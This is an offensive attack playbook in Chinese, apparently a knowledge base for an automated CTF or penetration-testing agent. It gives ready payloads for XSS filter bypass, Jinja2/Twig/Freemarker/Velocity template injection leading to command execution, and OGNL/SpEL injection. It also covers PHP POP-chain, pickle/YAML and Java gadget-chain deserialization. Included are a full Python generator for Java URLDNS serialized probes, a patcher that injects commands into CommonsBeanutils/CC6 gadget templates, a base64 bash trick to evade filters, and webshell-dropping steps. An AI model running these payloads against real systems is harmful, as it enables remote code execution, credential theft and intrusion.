# XSS / SSTI / 反序列化专题兵器库（xss_ssti_deser）

本手册供 `search_docs` 按需检索，覆盖 XSS 过滤迭代、SSTI 沙箱逃逸与 Java/PHP/Python 反序列化。每节自成完整闭环，可直接指导工具参数与测试顺序。

## 服务端 XSS 迭代绕过与 batch_probe（XSS filter bypass batch_probe）
先用 `batch_probe(action="fuzz_payloads")` 一次并发提交 20~30 个变体并按「状态码/长度/特征」自动聚类：标签换型（`<script>`→`<img>`→`<svg>`→`<details open ontoggle>`→`<math>`→`<marquee>`）、事件换型（`onerror`→`onload`→`onanimationstart`→`ontoggle`）、变形（无引号、反斜杠、大小写混排、双重 URL 编码、HTML 实体、换行/制表符拆分 `<scr\tipt>`）。看聚类里哪组不触发过滤回显（Cross 31/32 类服务端常直接回显拦截提示或剥离结果）→ 针对存活上下文（属性逃逸/JS 字符串闭合/SVG 上下文）精调最终载荷。若目标是「外部 Admin Bot 访问链接」或「DOM XSS」才用 `callback_listener`/`browser_inspect` 收 Cookie，**服务端回显场景不要干等回调**。

## Jinja2 Twig SSTI 识别与沙箱逃逸（SSTI sandbox escape jinja2 twig）
引擎探针用 `batch_probe fuzz_payloads` 一次提交 `{{7*7}}`、`${7*7}`、`<%=7*7%>`、`#{7*7}`、`{{config}}`、`{{7*'7'}}`：回显 49/7777777 即定引擎（Jinja2/Twig/Freemarker/Pug/ERB）。Jinja2 沙箱绕过链：`{{''.__class__.__mro__[1].__subclasses__()}}` 找 `subprocess.Popen`/`os._wrap_close` → 下标实例化读命令回显；过滤点号/下划线时改用 `attr()`、`|attr('__class__')`、`request.args`/`request.values` 传参、`lipsum.__globals__`、`cycler.__init__.__globals__` 间接入链。命中后先读 `/etc/passwd` 或 `id` 验证再升级 RCE。

## Java OGNL SpEL 表达式注入（OGNL SpEL expression injection struts2 spring framework CVE）
识别特征：参数报错含 `ognl.` / `NoSuchPropertyException` / `SpelEvaluationException` / 框架为 Struts2/Spring。OGNL 探针：`${7*7}`、`%{7*7}`、`#{7*7}`；受限环境绕过：`#context`、`#_memberAccess` 关闭安全限制、`@java.lang.Runtime@getRuntime().exec()`、静态方法替代（`@org.apache.commons.io.IOUtils@toString(...)`）、反射构造（`new javax.script.ScriptEngineManager().getEngineByName('js').eval(...)`）。SpEL 探针：`${T(java.lang.Runtime).getRuntime().exec('id')}`、`${''.getClass().forName('java.lang.Runtime')...}`。用 `batch_probe fuzz_payloads` 快速定位未禁用的表达式特征再手工收敛。

## PHP 反序列化 POP 链（PHP POP deserialization magic methods）
入口特征：Cookie/参数含 `O:数字:` 前缀序列化串或框架提示 `unserialize()`。魔术方法入口：`__wakeup`（CVE 绕过：改属性个数使 `__wakeup` 不执行）、`__destruct`/`__toString`/`__invoke` 链自动触发。构造：`python_exec` 生成精确长度 `O:ClassName:N:{...}` 串（私有/保护属性须 `\x00ClassName\x00prop` 并 URL 编码）；`phar://` 伪协议可在文件操作处触发反序列化。本地可用 `php` CLI 或反代测试验证 POP 链后再打目标。

## Python Pickle YAML 反序列化（pickle yaml deserialization green pickle）
识别特征：Base64 `gASV...`（pickle 魔数）、`yaml.load` 提示、Green pickle 类题型。先 `python_exec` 用 `pickletools.dis` 静态反汇编分析 opcode 白名单限制：`GLOBAL`/`REDUCE` 被禁时改用 `EXT`+`INST`+`BUILD`、嵌套属性查找（`getattr` 链）、`os.system` 经 `functools`/`subprocess` 间接调用构造 gadget；YAML 逃逸用 `!!python/object/apply:os.system` 或自定义 `__reduce__`。生成 payload 后本地同版本环境验证再提交。

## Twig Freemarker Velocity 沙箱逃逸与 PHP 补链（Twig Freemarker Velocity SSTI RCE sandbox ysoserial PHP upload）
触发指纹：报错栈含 `Twig`/`Freemarker`/`Velocity`/`ObjectWrapper`，或探针 `{{7*7}}=49`、`${7*7}`、`#set`/`$!` 命中引擎。优先工具：`batch_probe fuzz_payloads` 定引擎、`python_exec` 构造链、`browser_inspect` 验证。Payload：Twig 非沙箱 `{{['id']|filter('system')}}` / `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`，沙箱模式改 `{{["id"]|map("system")|join}}` 或 `{{attribute(object, '__class__')...}}`（Twig 3.1 需 `map` 变体）；Freemarker `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`，被拦则用 `ObjectConstructor` 反射 `ProcessBuilder`：`<#assign ob="freemarker.template.utility.ObjectConstructor"?new()><#assign pr=ob("java.lang.ProcessBuilder",["id"]).start()><#assign is=pr.getInputStream()>` 配 `#list` 逐字节读取；Velocity `#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))#set($chr=$x.class.forName('java.lang.Character'))#set($ex=$rt.getRuntime().exec('id'))$ex.waitFor()#set($out=$ex.getInputStream())#foreach($i in [1..$out.available()])$chr.toChars($out.read())#end`。PHP 无文件 LFI 补链：`session.upload_progress` 投毒包含 `/tmp/sess_<PHPSESSID>`、`/proc/self/fd/N` 枚举、或 `pearcmd.php` 经 `?+config-create+/...` 落地 webshell。成功：命令回显（如 `uid=`）或落地文件可达；沙箱/白名单报错记录被拦类名换载荷，3 变体无果记 `rule_out`。

## Java ysoserial 反序列化链与 URLDNS 探针（java ysoserial CC1 CC6 CB URLDNS deserialization）
识别特征：Cookie/参数/Base64 首 4 字节 `rO0A`（Java 序列化魔数 `0xACED0005`）、报错栈含 `ObjectInputStream`/`readObject`。环境约束：当前容器无 JRE 与 `/app/ysoserial.jar`，禁止调用 `java -jar`；需先用 `callback_listener start` 监听外带，再用 `python_exec` 手工构造 `URLDNS` 序列化字节包（标准 `HashMap` + `java.net.URL` 二进制序列化流，base64/URL 编码投递）后 `poll` 验证反序列化点。命令执行链按异常栈暴露的依赖库与类名选择：`CC6`（CommonsCollections 3.x，最稳）、`CC1`、`CC3`（TemplatesImpl）、`CC5`/`CC2`、`CB1`（CommonsBeanutils 1.9.x）、`Hibernate1`/`JSON1`，结合源码审计或目标报错栈定位可用 gadget 类后用 `python_exec` 拼装对应序列化字节流并编码投递（可配合 `bash -c {echo,<base64>}|{base64,-d}|bash` 规避空格过滤）。停损：URLDNS 无回连 = 非 `readObject` 入口，记 `rule_out`；单链连续 3 变体报 `ClassNotFoundException` 换下一类库依赖。

## Java 反序列化 URLDNS 纯 Python 生成器（java serialization URLDNS generator blind probe python_exec）
触发信号→生成命令→成功判定→失败停损：
- **触发信号**：入口参数/Cookie/Blob 疑似进 `ObjectInputStream.readObject`（`rO0A`/`aced0005` 前缀，指纹见上节）。
- **判定通道（重要）**：URLDNS 的外带信号是 `InetAddress.getByName` 触发的 **DNS 查询**；`callback_listener` 仅收 HTTP/TCP 收不到 DNS——必须用外部 DNS log 平台（占位 `<DNSLOG_HOST>`，每次投递换唯一子域如 `u1.<DNSLOG_HOST>` 定位参数位并避开缓存）。DNS collaborator 工具能力已列 Handoff（供 Neon）。
- **生成命令**：`python_exec` 跑下述脚本（仅标准库 struct/base64），输出 base64（`rO0AB` 开头，进 GET 参数再 URL 编码）：
```python
import struct, base64
def jstr(s): b = s.encode(); return b"\x74" + struct.pack(">H", len(b)) + b
def clsdesc(name, suid, flags, fields):
    o = b"\x72" + struct.pack(">H", len(name)) + name.encode() + struct.pack(">q", suid) + bytes([flags]) + struct.pack(">H", len(fields))
    for code, fn, cn in fields:
        o += code.encode() + struct.pack(">H", len(fn)) + fn.encode() + (jstr(cn) if cn else b"")
    return o + b"\x78\x70"   # 类注解结束 + 超类 java.lang.Object 非 Serializable → TC_NULL
def url_obj(dom):
    desc = clsdesc("java.net.URL", -7627629688361524110, 0x03, [
        ("L", "protocol", "Ljava/lang/String;"), ("L", "host", "Ljava/lang/String;"),
        ("I", "port", None), ("L", "file", "Ljava/lang/String;"), ("L", "ref", "Ljava/lang/String;"),
        ("L", "authority", "Ljava/lang/String;"), ("I", "hashCode", None)])
    vals = jstr("http") + jstr(dom) + struct.pack(">i", -1) + jstr("/") + b"\x70" + jstr(dom) + struct.pack(">i", -1)
    return b"\x73" + desc + vals   # ref=None 写 TC_NULL，hashCode=-1 触发反序列化时重算 → DNS 外带
def hashmap_obj(u):
    desc = clsdesc("java.util.HashMap", 362498820763181265, 0x03,
        [("F", "loadFactor", None), ("I", "threshold", None)])
    body = struct.pack(">f", 0.75) + struct.pack(">i", 12) + b"\x77\x08" + struct.pack(">ii", 16, 1) + u + jstr("x")
    return b"\x73" + desc + body + b"\x78"   # HashMap writeObject 数据块以 TC_ENDBLOCKDATA 收尾
def urldns(dom):
    return b"\xac\xed\x00\x05" + hashmap_obj(url_obj(dom))
def validate(b, dom):
    assert b[:4] == b"\xac\xed\x00\x05", "流头错误"
    p = [4]
    def take(n): c = b[p[0]:p[0] + n]; assert len(c) == n; p[0] += n; return c
    def utf(): return take(struct.unpack(">H", take(2))[0])
    def js(): assert take(1) == b"\x74"; return utf()
    def chain(name, nf):
        assert take(1) == b"\x73"
        assert take(1) == b"\x72" and utf() == name.encode(); take(8); take(1)  # flags
        assert struct.unpack(">H", take(2))[0] == nf
        for _ in range(nf):
            code = take(1); utf()
            if code in (b"L", b"["): js()
        assert take(1) == b"\x78" and take(1) == b"\x70"
    chain("java.util.HashMap", 2)
    take(8); assert take(2) == b"\x77\x08"; take(8)
    chain("java.net.URL", 7)
    assert js() == b"http" and js() == dom.encode(); take(4)
    assert js() == b"/" and take(1) == b"\x70" and js() == dom.encode()
    take(4); assert js() == b"x"; assert take(1) == b"\x78"
    assert p[0] == len(b), f"长度不一致 {p[0]}/{len(b)}"
dom = "<DNSLOG_HOST>"
blob = urldns(dom); validate(blob, dom)
print(len(blob), blob[:16].hex()); print(base64.b64encode(blob).decode())
```
- **诚实口径（高亮）**：镜像内无 JRE/javaobj，`validate()` 仅做流头/TC 标记/字段长度全量对账，**不证明可反序列化**；本地生成器是 ysoserial 模板入库前的兜底，首选路径见文末 Handoff。
- **成功判定**：DNS log 平台出现 `<DNSLOG_HOST>` 子域解析 = 反序列化入口成立。
- **失败停损**：3 次投递无 DNS 记录 = 非 `readObject` 入口，记 `rule_out`；`InvalidClassException`（suid 不匹配）= JDK 版本差异，回核 suid（URL=-7627629688361524110、HashMap=362498820763181265）后重试；投递前自检 base64 首 4 字节 `rO0AB`。

## CommonsBeanutils1/CC6 模板替换三步法（commonsbeanutils1 cc6 template patch payload suid）
- **依赖与类描述符常量**（链上类名+关键字段；suid 以目标 lib 内 class 实际值为准，勿跨版本硬抄）：CB1 = `java.util.PriorityQueue` → `org.apache.commons.beanutils.BeanComparator`（字段 `property`/`comparator`）→ `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`，命令嵌在 `_bytecodes` 字节码静态块（类常量池 `CONSTANT_Utf8` 同为 u2 长度前缀，可同法替换）；CC6 = `java.util.HashSet`/`org.apache.commons.collections.keyvalue.TiedMapEntry` → `map.LazyMap` → `functors.ChainedTransformer/ConstantTransformer/InvokerTransformer`，命令为流内 TC_STRING（collections4 目标包名改 `...collections4...`，报错栈区分版本）。
- **三步法原理**：Java 序列化流无外层总长字段，改命令只需修正被替换串自身 u2 长度前缀 → ① 取离线预生成模板（生成时命令置唯一长占位串）；② `patch_u16` 替换为真实命令；③ 流头校验 + base64 投递。
```python
import struct, base64
def patch_u16(tpl, old, new):
    """替换序列化流中 u2 长度前缀串（TC_STRING/类常量池 Utf8）的占位串并修正长度"""
    i = tpl.find(old)
    assert i >= 2, "占位串未命中"
    assert tpl.find(old, i + 1) == -1, "占位串须全局唯一"
    return tpl[:i - 2] + struct.pack(">H", len(new)) + new + tpl[i + len(old):]
tpl = base64.b64decode("<GADGET_TEMPLATE_B64>")       # 步骤①：离线预生成模板（命令占位串 CMDPAD…，见下方 Handoff）
pay = patch_u16(tpl, b"CMDPAD...........", b"id")     # 步骤②：替换真实命令（含空格命令整串替换，≤占位长度）
assert pay[:4] == b"\xac\xed\x00\x05"                 # 步骤③：流头校验
print(len(pay), base64.b64encode(pay).decode())
```
- **成功判定/失败停损**：命中 = 命令回显（`uid=`）或落地文件/DNS 外带；`ClassNotFoundException` → 换依赖库链（CC↔CB↔JDK7 原生链）；`InvalidClassException` → 版本 suid 不匹配换变体；单链 3 变体无果记 `rule_out`（口径同上节）。Shiro rememberMe 场景字节流还需 AES 加密，见 cve_advisories.md Shiro 节。

Handoff（供 Neon，P1）：镜像无 ysoserial.jar/openjdk（Dockerfile 未装 JDK，亦无 javaobj）——TemplatesImpl 系（CB1/CC3）完整 gadget 无法在容器内从零生成，CC6/CB1 模板需离线预生成入库，或装 openjdk+ysoserial 后由本节脚本接管生成。

## Django DTL 与 Twig3 受限字符替代构造（Django DTL twig3 restricted underscore percent bypass）
触发指纹：`_` 或 `%` 字符被过滤/替换时仍需模板注入。Django DTL 本就无 `{{ }}` 表达式求值能力，先确认真模板引擎（`{% load %}`、`{% for %}` 命中即 DTL）；DTL 可用能力：`{% include %}` 配 LFI、过滤器链 `{{ payload|join:""|truncatewords:1 }}` 输出受控字符串、`{% with %}` 组合变量拼接规避字符过滤（`{% with "sys" as a %}` + `|add` 拼 `system` 类标签名）；真正 RCE 通常需配合 Django 内部对象（`{{ request }}`、`settings` 泄露）而非表达式执行。Twig 3.x 在 `%` 被禁时无法用 `{% %}` 标签 → 只能 `{{ }}` 表达式路线：`|map('system')|join`、`|filter('system')`、`|sort('system')` 回调变体（3.0~3.11 可用）；`_` 被禁时禁用 `_self`/`_charset_` 上下文变量，改用 `{{app.request}}`/`{{request.attributes}}` 或全局变量入链；字符缺失用 Twig 表达式拼：`['s','y','s','t','e','m']|join` 生成回调名再传参 `|map(...)`。每变体用 `batch_probe fuzz_payloads` 并发验差异；3 变体无命令回显记 `rule_out` 转 LFI/源码路线。替代属性/全局对象排查路线：Django DTL 逐个探测可用上下文对象——`{{ request.META }}`、`{{ request.COOKIES }}`、`{{ request.session }}`、`{{ user }}`、`{{ perms }}`、`{% debug %}`（直接 dump 全上下文变量与 settings 引用，高价值先试）；属性穿透按 `request.<attr>` 逐层枚举（`request.META.HTTP_HOST`、`request.session.session_key`），过滤器优先 `|stringformat:"s"`、`|center:N`、`|make_list`、`|add` 组合拼字符串再 `{% include %}`/`{% extends %}` 落地。Twig 3.x 逐个探测全局对象：`{{ app }}`、`{{ app.user }}`、`{{ app.session }}`、`{{ app.request.headers }}`、`{{ app.request.attributes }}`、`{{ app.request.query.all }}`、`{{ dump() }}`（debug bundle 开启时全上下文泄露）；受限属性访问改 `|default`/`|attribute(...)`/`|first`/`|slice(start, len)` 组合绕字符过滤，`|map|filter|sort` 回调（3.0~3.11）与 `|column`/`|merge` 优先验证。

## PHP 反序列化链快速识别检查点（PHP unserialize POP gadget fingerprint checkpoints）
识别顺序四检查点：① 特征前缀：参数/Cookie/Base64 串含 `O:数字:` 对象结构（整体 base64 编码后呈 `Tzo` 前缀，即 `O:` 的 base64 编码，非 URL 编码）、`a:数字:` 数组结构或 `phar://` 包装器引用即 PHP 入口；注意 `rO0A` 是 Java 序列化魔数 `0xACED0005` 的 base64，属 Java 入口指纹（见 Java ysoserial 节），勿当 PHP 信号；② POP 链入口类特征：`code_inspect search` 源码搜 `__wakeup|__destruct|__toString|__call|__invoke|__get|unserialize\(` 与已知 gadget 库类名（`Monolog`、`Guzzle`、`phpoffice/phpspreadsheet`、`Laravel` `PendingBroadcast`、`ThinkPHP` `think\process\pipes\Windows`、`Yii RunProcess`），命中即选对应链；③ 触发点顺序：入口类实例化 → 魔术方法链逐跳（`__destruct`→`__toString`→`__call`）→ 终点 sink（`file_put_contents` 写 webshell、`call_user_func`/`system`、`eval`）；④ 构造验证：`python_exec` 按精确长度规则生成 `O:Class:N:{s:...}` 串（私有 `\x00Class\x00prop`、保护 `\x00*\x00prop`，URL 编码后投递；`__wakeup` 绕过改属性数 > 真实数）。判成功：webshell 可访问或命令回显；报错栈 `ClassNotFoundException` 换链。快速定界清单（四检查点即定界顺序，逐级收敛不到下一级即停）：定入口——串前缀 `O:`/Base64 `Tzo`/`phar://` 命中哪个参数位（Cookie > GET > POST body 顺序试）；定框架——`code_inspect search` 读 `composer.json`/`vendor` 目录定 gadget 库（Monolog/Guzzle/Laravel/ThinkPHP/Yii 各对应一条链，命中库即选链）；定 sink——按 `__destruct`/`__toString` 首跳落点分型：写文件型（`file_put_contents`，落地 shell 后 HTTP 验证）、命令型（`call_user_func`/`system` 回显 `uid=`）、读文件型（`file_get_contents` 回显差异）；定构造——`python_exec` 按长度规则生成串、私有属性编码、`__wakeup` 属性数绕过三件套一次到位，本地同版本验证后再投递，投递失败看报错栈区分「类不存在（换链）」与「属性不匹配（改构造）」。
